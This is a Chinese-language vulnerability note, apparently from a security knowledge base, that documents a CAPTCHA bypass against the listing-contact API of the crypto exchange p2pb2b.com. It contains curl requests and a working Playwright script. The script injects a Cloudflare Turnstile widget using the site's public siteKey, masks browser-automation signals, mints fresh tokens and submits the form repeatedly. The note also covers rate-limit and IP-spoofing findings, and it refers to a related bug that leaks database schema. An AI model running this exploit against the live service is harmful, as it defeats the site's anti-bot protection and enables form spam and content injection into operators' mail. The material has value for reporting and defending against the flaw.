# ── 前置 ──────────────────────────────────────────────
# 1) Xvfb + headful Chromium（headless 铸不出 token）+ Playwright
# 2) 浏览器直连: --no-proxy-server（有系统/mitm 代理时会掐断 challenges.cloudflare.com）
# 3) 不覆盖 UA、ignore_default_args=['--enable-automation']，去掉 navigator.webdriver
# 4) 公开 siteKey（示例）0x4AAAAAADRsvfuLMSTVfmPB —— 从 /listing 页 chunk 里 grep sitekey 获取
# 5) 无需账号 / Cookie

# ── 0) 负对照：确认服务端校验是真的 ─────────────────────
curl -sS --noproxy '*' -D - -X POST 'https://ieo-gw.p2pb2b.com/api/v2/send' \
  -H 'Content-Type: application/json' -H 'cf-turnstile-response: bogus' \
  --data-binary '{"type":"listing","message_subject":"t","message_text":"t","other_contact":"@x","site":"https://p2pb2b.com/listing","project_name":"t","email":"a@example.com","website":"https://example.com"}'
# 期望: 422 {"message":"Captcha verification failed"}

# ── 1) 页面上下文自建 widget，铸真 token ────────────────
from playwright.sync_api import sync_playwright
import time, json

SITEKEY = "0x4AAAAAADRsvfuLMSTVfmPB"
URL     = "https://p2pb2b.com/listing/"

with sync_playwright() as p:
    b = p.chromium.launch(headless=False, args=["--no-proxy-server",
        "--disable-blink-features=AutomationControlled"])
    pg = b.new_page()
    pg.goto(URL, wait_until="domcontentloaded")

    pg.evaluate("""() => {
        return new Promise(res => {
            const s = document.createElement('script');
            s.src = 'https://challenges.cloudflare.com/turnstile/v0/api.js?render=explicit';
            s.onload = res; document.head.appendChild(s);
        });
    }""")
    pg.wait_for_function("() => !!window.turnstile")

    pg.evaluate("""(sk) => {
        const d = document.createElement('div'); d.id = 'tdiv'; document.body.appendChild(d);
        window.turnstile.render('#tdiv', {
            sitekey: sk, appearance: 'always',
            callback: t => { window.__t = t; }
        });
    }""", SITEKEY)

    # 点一次 iframe 内的挑战（选择器按实际 DOM 调整）
    pg.click("iframe[src*='challenges.cloudflare.com'] >> body")

    token = None
    for _ in range(60):
        token = pg.evaluate("() => window.__t")
        if token: break
        time.sleep(0.5)
    print("token len =", len(token or ""))   # 实测 ~730

    # 需要第二枚时: pg.evaluate("() => { window.__t=null; turnstile.reset('#tdiv'); }")

# ── 2) 逐枚 token 提交（token 一次性）──────────────────
for tok in tokens:
    curl -sS --noproxy '*' -D - -X POST 'https://ieo-gw.p2pb2b.com/api/v2/send' \
      -H 'Content-Type: application/json' -H 'Accept: application/json' \
      -H "cf-turnstile-response: $tok" \
      --data-binary '{"type":"listing","message_subject":"New request - listing","message_text":"baseline test","other_contact":"@gwtest","site":"https://p2pb2b.com/listing","project_name":"GWTest","email":"gw-test@example.com","website":"https://example.com"}'
    # 期望: 200
    # {"response":{"mail":"Contact Sent Successfully"},"status":200,"errors":null}

# ── 3) 判据汇总 ───────────────────────────────────────
# - 假 token / 同一 token 二次使用 → 422 Captcha verification failed
#   ⇒ 服务端 siteverify 真实、token 一次性
# - 新铸 token 逐枚使用 → 连续 200 Contact Sent Successfully
#   ⇒ 反自动化可被程序化满足（绕过成立）
# - 响应头 x-ratelimit-limit: 60 ⇒ 60 次/分钟，按源 IP
#   X-Forwarded-For / X-Real-IP 伪造无效；CF-Connecting-IP 伪造被 Cloudflare 1000 拦

# ── 4) 失败 / 常见原因 ────────────────────────────────
# - headless 铸不出 token（widget 检测）→ 必须 Xvfb + headful
# - 铸 token 时走 mitm 代理 → iframe 请求/WS 被掐断，window.__t 一直为空
# - 复用同一 token → 422，被误判为"绕过失败"
# - 只看 HTTP 状态码：需同时确认返回体 "Contact Sent Successfully"
# - 字段完全由客户端控制（message_subject/message_text/project_name/other_contact）
#   内容进 contacts 表并触发运营邮件 ⇒ 表单滥用 / 内容注入 + 人机防护失效

# ── 关联 ─────────────────────────────────────────────
# 通用 Turnstile 自建 widget 手法见 KB 9880（Cloudflare Turnstile 公开 siteKey + render(appearance:always)）
# 同端点另一漏洞：KB 30756（超长 message_text 触发 Laravel QueryException 泄露 contacts 表结构）